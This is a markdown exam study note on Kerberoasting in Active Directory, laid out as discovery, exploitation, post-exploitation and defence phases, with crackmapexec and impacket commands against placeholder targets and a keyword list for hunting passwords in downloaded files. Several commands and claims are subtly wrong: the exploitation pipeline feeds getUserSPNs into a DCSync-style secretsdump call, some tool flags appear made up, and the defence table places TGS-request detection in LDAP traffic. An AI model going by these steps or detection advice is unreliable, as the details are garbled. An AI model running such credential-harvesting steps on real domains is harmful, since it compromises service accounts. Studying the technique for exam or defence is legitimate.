```markdown
---
tags:
  - cpts
  - penetration-testing
  - kerberoasting
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# Example High Finding - Kerberoasting

> **🎯 Objective:** Identify and exploit misconfigured services to obtain service account credentials through Kerberoasting.

---

## 📋 Overview

Kerberoasting is an attack technique that involves requesting a Ticket Granting Service (TGS) for a service principal name (SPN), which can then be cracked offline to reveal the password of the associated service account. This finding highlights the importance of securing SPNs and implementing strong authentication mechanisms.

**Key Concepts:**
- Kerberos
- TGS Tickets
- SPNs

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=ldap-search <target_ip>
```

### Service-Specific Enumeration
```bash
crackmapexec ldap <target_ip> -u user -p password --spns
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `krb5.keytab` | Keytab file containing SPNs and keys |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Misconfigured SPNs | Compromise of service account credentials | High |

### Misconfiguration Checklist
- [ ] Unsecured SPNs in Active Directory
- [ ] Weak or default passwords for service accounts
- [ ] Lack of monitoring and alerting on TGS requests

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Kerberoasting
```bash
impacket-getTGT user@domain.com password
impacket-getUserSPNs -no-pass user@domain.com | impacket-secretsdump -just-dc -no-pass user@domain.com DC-IP
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
crackmapexec smb <target_ip> -u service_account -p cracked_password --shares
```

### Persistence & Lateral Movement
```bash
crackmapexec smb <target_ip> -u service_account -p cracked_password --privs
```

---

## 🗺️ Exam Mental Model

```text
Kerberoasting -> SPNs -> TGS Tickets -> Offline Cracking -> Service Account Credentials
```

> [!SUCCESS] Kerberoasting Rule of Thumb
> Always check for misconfigured SPNs and monitor TGS requests to prevent unauthorized access.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Kerberoasting | Monitor LDAP traffic for unusual TGS requests | Implement strong password policies and secure SPNs |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Kerberoasting exploits misconfigured SPNs to obtain service account credentials.
> 2. Use tools like `impacket` and `crackmapexec` for reconnaissance and exploitation.
> 3. Monitor TGS requests and secure SPNs to prevent unauthorized access.

---

## 🔗 Related Topics

- [[Kerberos]]
- [[Active Directory Security]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Inlanefreight
- [ ] CTF Challenge: Kerberoasting
- [ ] Reproduce exploit manually without tools
```